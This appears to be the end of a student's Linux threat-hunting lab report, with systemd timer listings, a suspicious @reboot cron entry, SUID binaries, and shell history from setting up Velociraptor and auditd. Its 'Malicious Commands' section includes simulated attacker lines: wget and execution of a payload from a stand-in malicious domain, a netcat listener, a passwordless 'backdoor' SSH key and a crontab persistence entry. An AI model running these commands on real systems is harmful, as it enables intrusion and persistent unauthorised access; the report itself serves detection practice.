  slices.target                                                                                            loaded active active    Slice Units
  snapd.mounts-pre.target                                                                                  loaded active active    Mounting snaps
  snapd.mounts.target                                                                                      loaded active active    Mounted snaps
  sockets.target                                                                                           loaded active active    Socket Units
  swap.target                                                                                              loaded active active    Swaps
  sysinit.target                                                                                           loaded active active    System Initialization
  time-set.target                                                                                          loaded active active    System Time Set
  timers.target                                                                                            loaded active active    Timer Units
  veritysetup.target                                                                                       loaded active active    Local Verity Protected Volumes
  anacron.timer                                                                                            loaded active waiting   Trigger anacron every hour
  apt-daily-upgrade.timer                                                                                  loaded active waiting   Daily apt upgrade and clean activities
  apt-daily.timer                                                                                          loaded active waiting   Daily apt download activities
  dpkg-db-backup.timer                                                                                     loaded active waiting   Daily dpkg database backup timer
  e2scrub_all.timer                                                                                        loaded active waiting   Periodic ext4 Online Metadata Check for All Filesystems
  fstrim.timer                                                                                             loaded active waiting   Discard unused blocks once a week
  fwupd-refresh.timer                                                                                      loaded active waiting   Refresh fwupd metadata regularly
  logrotate.timer                                                                                          loaded active waiting   Daily rotation of log files
  man-db.timer                                                                                             loaded active waiting   Daily man-db regeneration
  motd-news.timer                                                                                          loaded active waiting   Message of the Day
  podman-auto-update.timer                                                                                 loaded active waiting   Podman auto-update timer
  systemd-tmpfiles-clean.timer                                                                             loaded active waiting   Daily Cleanup of Temporary Directories
  update-notifier-download.timer                                                                           loaded active waiting   Download data for packages that failed at package install time
  update-notifier-motd.timer                                                                               loaded active waiting   Check to see whether there is a new version of Ubuntu available

LOAD   = Reflects whether the unit definition was properly loaded.
ACTIVE = The high-level unit activation state, i.e. generalization of SUB.
SUB    = The low-level unit activation state, values depend on unit type.
220 loaded units listed. Pass --all to see loaded but inactive units, too.
To show all installed unit files use 'systemctl list-unit-files'.
--------------------------------- CronJob
@reboot /var/tmp/SecurityUpdate/svchost
--------------------------------- suid
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/gpasswd
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/chfn
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/mount
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/newgrp
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/chsh
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/passwd
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/umount
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/su
/snap/core22/2133/usr/bin/chfn
/snap/core22/2133/usr/bin/chsh
/snap/core22/2133/usr/bin/gpasswd
/snap/core22/2133/usr/bin/mount
/snap/core22/2133/usr/bin/newgrp
/snap/core22/2133/usr/bin/passwd
/snap/core22/2133/usr/bin/su
/snap/core22/2133/usr/bin/sudo
/snap/core22/2133/usr/bin/umount
/snap/core22/2133/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core22/2133/usr/lib/openssh/ssh-keysign
/snap/core22/2133/usr/libexec/polkit-agent-helper-1
/snap/core22/2139/usr/bin/chfn
/snap/core22/2139/usr/bin/chsh
/snap/core22/2139/usr/bin/gpasswd
/snap/core22/2139/usr/bin/mount
/snap/core22/2139/usr/bin/newgrp
/snap/core22/2139/usr/bin/passwd
/snap/core22/2139/usr/bin/su
/snap/core22/2139/usr/bin/sudo
/snap/core22/2139/usr/bin/umount
/snap/core22/2139/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core22/2139/usr/lib/openssh/ssh-keysign
/snap/core22/2139/usr/libexec/polkit-agent-helper-1
/usr/bin/fusermount3
/usr/bin/gpasswd
/usr/bin/pkexec
/usr/bin/chfn
/usr/bin/mount
/usr/bin/newuidmap
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/passwd
/usr/bin/newgidmap
/usr/bin/umount
/usr/bin/sudo
/usr/bin/su
/usr/libexec/polkit-agent-helper-1
/usr/sbin/pppd
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/snapd/snap-confine
/usr/lib/xorg/Xorg.wrap
--------------------------------- Malicious Commands
chmod +x /usr/local/bin/velociraptor
velociraptor config generate -i
nano /root/server.config.yaml
nano /lib/systemd/system/velociraptor.service
systemctl daemon-reload
systemctl enable --now velociraptor
systemctl status velociraptor
systemctl restart velociraptor.service 
nano /root/server.config.yaml
systemctl restart velociraptor.service 
cls
clear
the key should be located in HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated however. The "Installer" section is non existent meaning the key doesnt exist
for whatever reason I was only able to locate 17 registry keys using the hunt function. Lets move to windows now
ls
pwd
cat server.config.yaml 
wget http://malicious-domain.com/payload.sh
chmod +x payload.sh
./payload.sh
nc -lvp 4444
ssh-keygen -t rsa -b 4096 -f /root/.ssh/backdoor_key -N ""
echo "* * * * * /tmp/persistence.sh" | crontab -
cd .ssh
cd /.ssh
wget http://malicious-domain.com/payload.sh
chmod +x payload.sh
./payload.sh
nc -lvp 4444
ssh-keygen -t rsa -b 4096 -f /root/.ssh/backdoor_key -N ""
echo "* * * * * /tmp/persistence.sh" | crontab -
apt install net-tools
cls
cleart
clear
install auditd
apt install auditd
clear
wget https://raw.githubusercontent.com/Neo23x0/auditd/refs/heads/master/auditrules -O /etc/audit/rules.d/audit.rules
clear
wget https://raw.githubusercontent.com/Neo23x0/auditd/refs/heads/master/audit.rules -O /etc/audit/rules.d/audit.rules
clear
systemctl restart audit.d
cleart
clear
systemctl restart auditd
systemctl status auditd
clear
tail /var/log/audit/auditlog
clear
tail /var/log/audit/audit.log
clear
wget https://research.cyfidant.com
clear
cat /var/log/audit/audit.log | grep wget
clear
grep wget /var/log/audit/audit.loc
grep wget /var/log/audit/audit.log
grep https://research.cyfidant.com /var/log/audit/audit.log
</pre>
</pre>
</td></tr>
</table>
</body></html>